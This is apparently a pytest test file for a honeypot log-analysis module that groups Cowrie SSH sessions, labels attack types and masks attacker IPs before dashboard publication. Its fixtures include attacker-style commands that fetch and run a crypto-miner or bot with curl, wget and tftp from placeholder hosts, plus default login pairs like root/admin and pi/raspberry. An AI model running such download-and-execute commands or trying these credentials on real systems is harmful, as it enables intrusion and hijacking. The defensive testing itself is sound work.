"""Tests for the pandas-free building blocks in analysis/events.py."""
import json

import pytest

from events import (clean_command, count_events, drop_mine, group_sessions, is_hidden,
                    parse_hidden_terms, parse_lines, parse_my_ips, summarize_session,
                    tried_download)


def test_events_module_does_not_need_pandas():
    # the live pipeline (Lambda) must be able to use it without pandas
    import events
    source = open(events.__file__).read()
    assert "import pandas" not in source
    assert "from pandas" not in source


# --- parse_lines ---------------------------------------------------------------

def test_parse_lines_reads_json_lines():
    lines = [json.dumps({"eventid": "a"}) + "\n", json.dumps({"eventid": "b"}) + "\n"]
    assert [e["eventid"] for e in parse_lines(lines)] == ["a", "b"]


def test_parse_lines_skips_blank_and_broken_lines():
    lines = ["\n", '{"eventid": "ok"}\n', '{"eventid": "cut in ha', "   ", "[1, 2]", "42"]
    assert parse_lines(lines) == [{"eventid": "ok"}]


# --- my own IPs ----------------------------------------------------------------

def test_parse_my_ips_always_has_localhost():
    assert parse_my_ips("") == {"127.0.0.1"}
    assert parse_my_ips(None) == {"127.0.0.1"}


def test_parse_my_ips_trims_and_skips_empty():
    assert parse_my_ips(" 203.0.113.7, ,198.51.100.4,") == {
        "127.0.0.1", "203.0.113.7", "198.51.100.4"}


def test_parse_hidden_terms_lowercases_trims_and_skips_empty():
    assert parse_hidden_terms(None) == set()
    assert parse_hidden_terms("") == set()
    assert parse_hidden_terms(" Acme, ,secret-proj,") == {"acme", "secret-proj"}


def test_is_hidden_matches_part_of_the_value_ignoring_case():
    terms = {"acme"}
    assert is_hidden("ACME2026!", terms)                  # a password built on the term
    assert is_hidden('grep -ril "acme" /etc', terms)      # a command mentioning it
    assert not is_hidden("123456", terms)
    assert not is_hidden("acme", set())                   # no terms: nothing hidden
    assert not is_hidden(123456, terms)                   # non-text values work too


def test_drop_mine():
    events = [{"src_ip": "203.0.113.7"}, {"src_ip": "185.220.101.7"}, {"eventid": "no ip"}]
    assert drop_mine(events, {"203.0.113.7"}) == [{"src_ip": "185.220.101.7"},
                                                  {"eventid": "no ip"}]


# --- sessions ------------------------------------------------------------------

def cmd(session, text, ip="1.1.1.1"):
    return {"session": session, "src_ip": ip, "eventid": "cowrie.command.input", "input": text}


def test_group_sessions_keeps_order():
    events = [cmd("a", "1"), cmd("b", "2"), cmd("a", "3")]
    grouped = group_sessions(events)
    assert list(grouped) == ["a", "b"]
    assert [e["input"] for e in grouped["a"]] == ["1", "3"]


def test_summarize_session():
    events = [{"session": "s", "src_ip": "1.1.1.1", "eventid": "cowrie.session.connect"},
              cmd("s", "curl -o /tmp/xmrig http://x"), cmd("s", "/tmp/xmrig")]
    assert summarize_session(events) == {
        "session": "s", "src_ip": "1.1.1.1", "n_commands": 2,
        "attack_type": "crypto-miner", "downloaded": True}


def test_summarize_session_without_commands_is_none():
    events = [{"session": "s", "eventid": "cowrie.session.connect"}]
    assert summarize_session(events) is None


def test_summarize_session_handles_missing_input():
    events = [{"session": "s", "eventid": "cowrie.command.input"}]
    assert summarize_session(events)["attack_type"] == "other"


@pytest.mark.parametrize("commands, expected", [
    (["wget http://x/a"], True), (["CURL http://x"], True),
    (["tftp -g x"], True), (["uname -a"], False), ([], False)])
def test_tried_download(commands, expected):
    assert tried_download(commands) is expected


# --- count_events --------------------------------------------------------------

def ev(eventid, ts="2026-11-24T11:09:41.491783Z", **fields):
    return {"eventid": eventid, "timestamp": ts, **fields}


def test_counts_connections_per_day_and_hour():
    counts = count_events([
        ev("cowrie.session.connect", "2026-11-24T11:00:00Z", src_ip="1.1.1.1"),
        ev("cowrie.session.connect", "2026-11-24T11:30:00Z", src_ip="2.2.2.2"),
        ev("cowrie.session.connect", "2026-11-25T03:00:00Z", src_ip="1.1.1.1"),
    ])
    assert counts[("2026-11-24", "connections", "")] == 2
    assert counts[("2026-11-25", "connections", "")] == 1
    assert counts[("2026-11-24", "hour", "11")] == 2
    assert counts[("2026-11-25", "hour", "03")] == 1


def test_counts_countries_only_with_a_lookup():
    events = [ev("cowrie.session.connect", src_ip="1.1.1.1"),
              ev("cowrie.session.connect", src_ip="2.2.2.2")]
    lookup = {"1.1.1.1": "Australia", "2.2.2.2": "France"}.get

    counts = count_events(events, country=lookup)
    assert counts[("2026-11-24", "country", "Australia")] == 1
    assert counts[("2026-11-24", "country", "France")] == 1

    assert not any(metric == "country" for _, metric, _ in count_events(events))


def test_counts_logins():
    counts = count_events([
        ev("cowrie.login.failed", username="root", password="123456"),
        ev("cowrie.login.success", username="root", password="admin"),
    ])
    day = "2026-11-24"
    assert counts[(day, "login_attempts", "")] == 2
    assert counts[(day, "logins_accepted", "")] == 1
    assert counts[(day, "username", "root")] == 2
    assert counts[(day, "password", "123456")] == 1
    assert counts[(day, "password", "admin")] == 1


def test_counts_commands_and_files():
    counts = count_events([
        ev("cowrie.command.input", input="  uname -a  "),
        ev("cowrie.command.input", input="uname -a"),
        ev("cowrie.command.input", input="   "),
        ev("cowrie.session.file_upload", filename="sshd"),
        ev("cowrie.session.file_download", url="http://x/bot.sh"),
    ])
    day = "2026-11-24"
    assert counts[(day, "commands", "")] == 3          # every command typed
    assert counts[(day, "command", "uname -a")] == 2   # blank one not in the top list
    assert counts[(day, "file_uploads", "")] == 1
    assert counts[(day, "file_downloads", "")] == 1


def test_counts_never_contain_raw_ips():
    # attacker IPs, and third-party IPs inside commands and passwords,
    # must not end up in anything the dashboard could publish
    counts = count_events([
        ev("cowrie.session.connect", src_ip="185.220.101.7"),
        ev("cowrie.login.failed", username="185.220.101.7", password="10.0.0.1"),
        ev("cowrie.command.input", input="./sshd 45.9.1.2 45.9.1.3"),
    ], country=lambda ip: "Germany")
    keys = " ".join(key for _, _, key in counts)
    assert "185.220.101.7" not in keys
    assert "10.0.0.1" not in keys
    assert "45.9.1.2" not in keys
    assert ("2026-11-24", "command", "./sshd 45.9.x.x 45.9.x.x") in counts


def test_batches_add_up():
    a = count_events([ev("cowrie.session.connect", src_ip="1.1.1.1")])
    b = count_events([ev("cowrie.session.connect", src_ip="2.2.2.2")])
    assert (a + b)[("2026-11-24", "connections", "")] == 2


def test_clean_command_cuts_long_lines():
    assert clean_command("x" * 100) == "x" * 60
    assert clean_command(None) == ""


# --- latest activity ------------------------------------------------------------

from events import RECENT_COMMANDS, file_name, recent_entry, session_facts  # noqa: E402


def s(eventid, ts, **fields):
    """An event of session "s1" from an attacker IP."""
    return ev(eventid, ts, session="s1", src_ip="185.220.101.7", **fields)


def test_file_name_of_real_drops_only():
    assert file_name(ev("cowrie.session.file_upload", filename="sshd")) == "sshd"
    assert file_name(ev("cowrie.session.file_download",
                        url="http://45.9.1.2/bins/x86.bot?a=1")) == "x86.bot"
    # "printf ... > filter" is logged as a download without a URL: not a drop
    assert file_name(ev("cowrie.session.file_download", destfile="/root/filter")) == ""
    assert file_name(ev("cowrie.session.file_upload", filename="10.0.0.1.sh")) == "10.0.x.x.sh"


def test_recent_entry_of_a_session_that_logged_in_and_ran_commands():
    facts = session_facts([
        s("cowrie.session.connect", "2026-11-24T11:00:00.123Z"),
        s("cowrie.login.failed", "2026-11-24T11:00:01Z", username="admin", password="x"),
        s("cowrie.login.success", "2026-11-24T11:00:02Z", username="root", password="y"),
        s("cowrie.login.success", "2026-11-24T11:00:03Z", username="root", password="y"),
        s("cowrie.command.input", "2026-11-24T11:00:04Z", input="uname -a"),
        s("cowrie.command.input", "2026-11-24T11:00:05Z", input="./sshd 45.9.1.2"),
        s("cowrie.session.file_upload", "2026-11-24T11:00:06Z", filename="sshd"),
        s("cowrie.session.file_upload", "2026-11-24T11:00:07Z", filename="sshd"),
        s("cowrie.session.closed", "2026-11-24T11:01:00Z"),
    ], country=lambda ip: "Germany")
    entry = recent_entry(facts["s1"])
    assert entry == {
        "closed_at": "2026-11-24T11:01:00Z",
        "time": "2026-11-24T11:00:00Z",       # when it started, to the second
        "country": "Germany",
        "usernames": ["admin", "root"],       # each name once
        "logins": 3,
        "login_ok": True,
        "attack_type": "reconnaissance",
        "n_commands": 2,
        "commands": ["uname -a", "./sshd 45.9.x.x"],
        "files": ["sshd"],
    }
    assert "185.220.101.7" not in str(entry) and "password" not in entry


def test_scans_and_unfinished_sessions_are_not_listed():
    scan = session_facts([s("cowrie.session.connect", "2026-11-24T11:00:00Z"),
                          s("cowrie.session.closed", "2026-11-24T11:00:01Z")])
    assert recent_entry(scan["s1"]) is None
    still_open = session_facts([s("cowrie.command.input", "2026-11-24T11:00:00Z", input="ls")])
    assert recent_entry(still_open["s1"]) is None


def test_login_without_commands_is_listed_without_a_label():
    facts = session_facts([
        s("cowrie.login.failed", "2026-11-24T11:00:01Z", username="pi", password="raspberry"),
        s("cowrie.session.closed", "2026-11-24T11:00:02Z"),
    ])
    entry = recent_entry(facts["s1"])
    assert entry["attack_type"] is None and entry["login_ok"] is False
    assert entry["time"] == "2026-11-24T11:00:02Z"   # no connect seen: close time
    assert entry["country"] == "Unknown"


def test_recent_entry_keeps_a_limited_number_of_commands():
    facts = session_facts(
        [s("cowrie.command.input", "2026-11-24T11:00:00Z", input=f"echo {i} " + "x" * 300)
         for i in range(50)] + [s("cowrie.session.closed", "2026-11-24T11:01:00Z")])
    entry = recent_entry(facts["s1"])
    assert entry["n_commands"] == 50
    assert len(entry["commands"]) == RECENT_COMMANDS
    assert all(len(c) <= 200 for c in entry["commands"])
